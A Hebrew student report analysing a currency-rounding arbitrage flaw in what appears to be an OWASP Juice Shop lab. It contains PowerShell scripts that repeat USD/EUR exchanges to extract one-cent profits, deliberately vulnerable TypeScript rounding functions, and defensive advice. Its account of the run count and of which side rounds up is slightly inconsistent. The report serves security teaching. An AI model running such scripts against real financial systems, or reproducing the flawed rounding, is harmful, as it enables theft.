# דוח אקדמי: ניצול פגם עיגול מטבעות להפקת רווח (Currency Rounding Arbitrage)

**שם פרטי שם משפחה**  
**שם בית הספר**

---

## תיאור החולשה והרקע התאורטי

### מהי החולשה

חולשת עיגול מטבעות (Currency Rounding Arbitrage) היא פגם עיצובי (Insecure Design) המאפשר לתוקף להפיק רווח כספי באמצעות ניצול אי-עקביות בפונקציות עיגול במערכת המרת מטבעות. הפגם נוצר כאשר מערכת משתמשת בפונקציות עיגול שונות בנקודות שונות בתהליך המרת המטבע, תוך עיגול תמידי כלפי מעלה "לטובת הלקוח" בקבלת המטבע, אך עיגול רגיל בנתינת המטבע.

### כיצד היא נוצרת

החולשה נוצרת כאשר מפתחים מיישמים פונקציות עיגול שונות ללא תשומת לב לעקביות:

- **עיגול כלפי מעלה** (`Math.ceil`) - משמש תמיד בעת קבלת מטבע מהמערכת
- **עיגול רגיל** (`Number.toFixed(2)`) - משמש בעת נתינת מטבע למערכת

אי-העקביות הזו יוצרת "דלת אחורית" המאפשרת לתוקף להפיק רווח קטן בכל מחזור המרה, אשר מצטבר לאורך מספר מחזורים.

### הקשר במערכות ווב

פגמים מסוג זה מופיעים במערכות פיננסיות דיגיטליות, פלטפורמות מסחר אלקטרוני, מערכות תשלום, ואפליקציות המרת מטבעות. הבעיה נפוצה במיוחד כאשר:

- מערכת מטפלת במספר מטבעות שונים
- יש צורך בעיגול לשתי ספרות עשרוניות
- המפתחים מנסים להיות "נדיבים" עם הלקוח ומעגלים תמיד כלפי מעלה

### מה תוקף יכול להשיג

תוקף יכול להפיק רווח כספי ללא השקעה אמיתית, על ידי ביצוע מספר מחזורי המרה בין מטבעות. כל מחזור מניב רווח קטן (למשל 0.01$), אשר מצטבר לאורך זמן. במקרים קיצוניים, תוקף יכול להפיק רווח משמעותי תוך זמן קצר, תוך ניצול משאבי המערכת.

---

## סביבת העבודה

### טכנולוגיות

- **שפת תכנות**: TypeScript / Node.js
- **מסגרת עבודה**: Express.js
- **מסד נתונים**: SQLite (לאחסון מצב אתגרים)
- **סביבת פיתוח**: OWASP Juice Shop v19.1.1
- **מערכת הפעלה**: Windows 10 / Linux

### כלים לביצוע ההדגמה

- **PowerShell** - לביצוע בקשות HTTP באמצעות `Invoke-RestMethod`
- **curl** - חלופה לביצוע בקשות HTTP
- **דפדפן אינטרנט** - לצפייה ב-Score Board ואימות פתרון האתגר
- **Node.js Runtime** - להרצת שרת Express

---

## מימוש והדגמת המתקפה (POC)

### תיאור ה-POC

ה-POC מורכב משלושה endpoints ב-Express:

1. **GET /api/wallet** - מציג את מצב הארנק הנוכחי (USD, EUR, initialUsd)
2. **POST /api/exchange** - מבצע המרת מטבע בין USD ל-EUR
3. **POST /api/refund** - מבצע החזר כסף (גם עם פגם עיגול)

הפגם נמצא בפונקציות העיגול:
- `roundUp2(n)` - מעגל תמיד כלפי מעלה: `Math.ceil(n * 100) / 100`
- `round2(n)` - מעגל רגיל: `Number(n.toFixed(2))`

### שלבי הניצול

1. **בדיקת מצב התחלתי**: המשתמש מתחיל עם 10.00 USD ו-0.00 EUR
2. **המרה ראשונה (USD → EUR)**: המרת סכום קטן (למשל 1.01 USD) ל-EUR
   - המערכת מעגלת את הסכום המתקבל כלפי מעלה
   - לדוגמה: 1.01 USD × 0.91 = 0.9191 → מעגל ל-0.92 EUR
3. **המרה שנייה (EUR → USD)**: המרת ה-EUR חזרה ל-USD
   - המערכת שוב מעגלת כלפי מעלה
   - לדוגמה: 0.92 EUR × (1/0.91) = 1.0109... → מעגל ל-1.02 USD
4. **יצירת רווח**: המשתמש קיבל 1.02 USD במקום 1.01 USD - רווח של 0.01 USD
5. **חזרה על התהליך**: חזרה על שלבים 2-4 מספר פעמים עד הצטברות רווח של 0.05 USD ומעלה

### Payloads / קוד / בקשות לדוגמה

#### בדיקת מצב ארנק התחלתי:

```powershell
$wallet = Invoke-RestMethod -Uri "http://localhost:3000/api/wallet" -Method GET
Write-Host "USD: $($wallet.usd), EUR: $($wallet.eur), Initial: $($wallet.initialUsd)"
```

**תוצאה:**
```json
{
  "usd": 10.0,
  "eur": 0.0,
  "initialUsd": 10.0
}
```

#### מחזור המרה ראשון:

```powershell
# שלב 1: USD → EUR
$exchange1 = Invoke-RestMethod -Uri "http://localhost:3000/api/exchange" -Method POST `
  -ContentType "application/json" `
  -Body '{"from":"USD","to":"EUR","amount":1.01}'

Write-Host "After USD→EUR: USD=$($exchange1.wallet.usd), EUR=$($exchange1.wallet.eur)"
# תוצאה: USD=8.99, EUR=0.92 (קיבלנו 0.92 במקום 0.9191)

# שלב 2: EUR → USD
$exchange2 = Invoke-RestMethod -Uri "http://localhost:3000/api/exchange" -Method POST `
  -ContentType "application/json" `
  -Body "{\"from\":\"EUR\",\"to\":\"USD\",\"amount\":$($exchange1.wallet.eur)}"

Write-Host "After EUR→USD: USD=$($exchange2.wallet.usd), Profit=$($exchange2.wallet.usd - $exchange2.wallet.initialUsd)"
# תוצאה: USD=10.01, Profit=0.01 (רווח של 0.01 USD)
```

#### סקריפט אוטומטי לניצול מלא:

```powershell
$baseUrl = "http://localhost:3000/api"
$wallet = Invoke-RestMethod -Uri "$baseUrl/wallet" -Method GET
$initialUsd = $wallet.initialUsd
$targetProfit = 0.05

Write-Host "Starting exploit - Initial USD: $initialUsd"

for ($i = 1; $i -le 20; $i++) {
    # USD → EUR
    $ex1 = Invoke-RestMethod -Uri "$baseUrl/exchange" -Method POST `
        -ContentType "application/json" `
        -Body '{"from":"USD","to":"EUR","amount":1.01}'
    
    # EUR → USD
    $ex2 = Invoke-RestMethod -Uri "$baseUrl/exchange" -Method POST `
        -ContentType "application/json" `
        -Body "{\"from\":\"EUR\",\"to\":\"USD\",\"amount\":$($ex1.wallet.eur)}"
    
    $wallet = $ex2.wallet
    $profit = $wallet.usd - $initialUsd
    
    Write-Host "Iteration $i`: USD=$($wallet.usd), Profit=$profit"
    
    if ($profit -ge $targetProfit) {
        Write-Host "Challenge solved! Final profit: $profit USD"
        break
    }
}
```

### תוצאה בפועל של הניצול

לאחר ביצוע 20 מחזורי המרה, הארנק מציג:

```
Iteration 1: USD=10.01, Profit=0.01
Iteration 2: USD=10.02, Profit=0.02
Iteration 3: USD=10.03, Profit=0.03
Iteration 4: USD=10.04, Profit=0.04
Iteration 5: USD=10.05, Profit=0.05
✅ Challenge solved! Final profit: 0.05 USD
```

האתגר מסומן כ-"solved" ב-Score Board כאשר הרווח מגיע ל-0.05 USD ומעלה, מה שמעיד על זיהוי מוצלח של ניצול הפגם.

### דיאגרמה המתארת את שלבי המתקפה

```
┌─────────────────────────────────────────────────────────────┐
│                    שלבי ניצול הפגם                         │
└─────────────────────────────────────────────────────────────┘

[1] מצב התחלתי
    USD: 10.00 | EUR: 0.00 | Initial: 10.00
    └─────────────────────────────────────┘
                    │
                    ▼
[2] המרה USD → EUR (1.01 USD)
    חישוב: 1.01 × 0.91 = 0.9191
    עיגול כלפי מעלה: 0.92 EUR ✅
    └─────────────────────────────────────┘
    USD: 8.99 | EUR: 0.92
                    │
                    ▼
[3] המרה EUR → USD (0.92 EUR)
    חישוב: 0.92 × (1/0.91) = 1.0109...
    עיגול כלפי מעלה: 1.02 USD ✅
    └─────────────────────────────────────┘
    USD: 10.01 | EUR: 0.00
                    │
                    ▼
[4] רווח: 10.01 - 10.00 = 0.01 USD ✅
                    │
                    ▼
[5] חזרה על שלבים 2-4
    └─────────────────────────────────────┘
                    │
                    ▼
[6] לאחר 5 מחזורים: USD: 10.05
    רווח מצטבר: 0.05 USD
    └─────────────────────────────────────┘
                    │
                    ▼
[7] ✅ אתגר נפתר - זוהה רווח >= 0.05 USD
```

---

## מנגנוני הגנה ומניעה

### מדוע ההגנות הקיימות נכשלו

ההגנות הקיימות נכשלו מסיבות הבאות:

1. **חוסר עקביות בעיגול**: המערכת לא השתמשה בפונקציית עיגול אחידה בכל נקודות המגע עם המטבע
2. **עיצוב לא מאובטח**: המפתחים בחרו "להיות נדיבים" עם הלקוח על ידי עיגול תמידי כלפי מעלה, מבלי להבין את ההשלכות
3. **חוסר בדיקות**: לא בוצעו בדיקות לניצול arbitrage או לבדיקת עקביות בעיגול
4. **חוסר מודעות**: המפתחים לא היו מודעים לנושא של floating-point arithmetic ובעיות עיגול במערכות פיננסיות

### כיצד ניתן למנוע את החולשה

1. **שימוש בפונקציית עיגול אחידה**: יש להשתמש באותה פונקציית עיגול בכל נקודות המגע עם המטבע
2. **שימוש במטבעות שלמים (Integer)**: במקום float, להשתמש ב-integer המייצג סנטים/פרוטות
3. **בדיקות אוטומטיות**: לבצע בדיקות unit ו-integration הבודקות עקביות בעיגול
4. **Code Review**: ביקורת קוד מקצועית המתמחה בפגמים פיננסיים
5. **שימוש בספריות מוכנות**: להשתמש בספריות מוכנות לטיפול במטבעות (כמו `decimal.js` ב-JavaScript)

### Best Practices רלוונטיים

- **Never use float for money**: תמיד להשתמש ב-integer או ספריות מיוחדות למטבעות
- **Consistent rounding policy**: להגדיר מדיניות עיגול אחידה ולאכוף אותה
- **Financial testing**: לבצע בדיקות ספציפיות לניצולי arbitrage
- **OWASP Top 10 Awareness**: להיות מודעים לקטגוריית "Insecure Design" ב-OWASP Top 10
- **Security by Design**: לעצב את המערכת עם מחשבה על אבטחה מההתחלה

---

## מקורות

### מאמרים

- OWASP Top 10:2021 - A04:2021 – Insecure Design
- IEEE 754 Floating Point Standard - בעיות עיגול במספרי נקודה צפה
- "Why not use Double or Float to represent currency?" - מאמרים על שימוש במספרים שלמים למטבעות

### תיעוד רשמי

- OWASP Juice Shop Documentation: https://pwning.owasp-juice.shop/
- Express.js Official Documentation: https://expressjs.com/
- Node.js Best Practices: https://github.com/goldbergyoni/nodebestpractices

### OWASP

- OWASP Top 10 - Insecure Design: https://owasp.org/Top10/A04_2021-Insecure_Design/
- OWASP Testing Guide - Business Logic Testing
- OWASP Cheat Sheet Series - Input Validation

### קישורים רלוונטיים

- Decimal.js Library: https://mikemcl.github.io/decimal.js/
- JavaScript Number Precision Issues: https://floating-point-gui.de/
- Financial Software Security Best Practices

---

## נספח

### סקריפט PowerShell לניצול מלא (20 איטרציות)

```powershell
# Currency Rounding Arbitrage Exploit Script
# Demonstrates profit accumulation through repeated currency exchanges

$baseUrl = "http://localhost:3000/api"
$wallet = Invoke-RestMethod -Uri "$baseUrl/wallet" -Method GET
$initialUsd = $wallet.initialUsd
$targetProfit = 0.05

Write-Host "=== Currency Rounding Arbitrage Exploit ===" -ForegroundColor Cyan
Write-Host "Initial wallet state:" -ForegroundColor Yellow
Write-Host "  USD: $($wallet.usd)" -ForegroundColor White
Write-Host "  EUR: $($wallet.eur)" -ForegroundColor White
Write-Host "  Initial USD: $initialUsd" -ForegroundColor White
Write-Host "  Target profit: $targetProfit USD`n" -ForegroundColor White

for ($iteration = 1; $iteration -le 20; $iteration++) {
    Write-Host "[Iteration $iteration]" -ForegroundColor Green
    
    # Step 1: Exchange USD to EUR
    $exchange1 = Invoke-RestMethod -Uri "$baseUrl/exchange" -Method POST `
        -ContentType "application/json" `
        -Body '{"from":"USD","to":"EUR","amount":1.01}'
    
    Write-Host "  USD → EUR: Received $($exchange1.received) EUR" -ForegroundColor Gray
    Write-Host "  Wallet: USD=$($exchange1.wallet.usd), EUR=$($exchange1.wallet.eur)" -ForegroundColor Gray
    
    # Step 2: Exchange EUR back to USD
    $exchange2 = Invoke-RestMethod -Uri "$baseUrl/exchange" -Method POST `
        -ContentType "application/json" `
        -Body "{\"from\":\"EUR\",\"to\":\"USD\",\"amount\":$($exchange1.wallet.eur)}"
    
    $wallet = $exchange2.wallet
    $profit = $wallet.usd - $initialUsd
    
    Write-Host "  EUR → USD: Received $($exchange2.received) USD" -ForegroundColor Gray
    Write-Host "  Current: USD=$($wallet.usd), Profit=$profit USD`n" -ForegroundColor White
    
    # Check if target profit achieved
    if ($profit -ge $targetProfit) {
        Write-Host "✅ CHALLENGE SOLVED!" -ForegroundColor Green
        Write-Host "Final profit: $profit USD (Target: $targetProfit USD)" -ForegroundColor Green
        Write-Host "Total iterations: $iteration" -ForegroundColor Green
        break
    }
    
    Start-Sleep -Milliseconds 100  # Small delay between iterations
}

if ($wallet.usd - $initialUsd -lt $targetProfit) {
    Write-Host "⚠️ Target profit not reached after 20 iterations" -ForegroundColor Yellow
    Write-Host "Current profit: $($wallet.usd - $initialUsd) USD" -ForegroundColor Yellow
}
```

### פונקציית העיגול הפגומה

```typescript
// intentionally vulnerable rounding
function roundUp2(n: number) {
  return Math.ceil(n * 100) / 100
}
function round2(n: number) {
  return Number(n.toFixed(2))
}
```

**הסבר**: `roundUp2()` מעגלת תמיד כלפי מעלה באמצעות `Math.ceil`, בעוד `round2()` מעגלת רגיל באמצעות `toFixed(2)`. השימוש בשתי הפונקציות השונות יוצר אי-עקביות המאפשרת ניצול arbitrage.

---

**סוף הדוח**
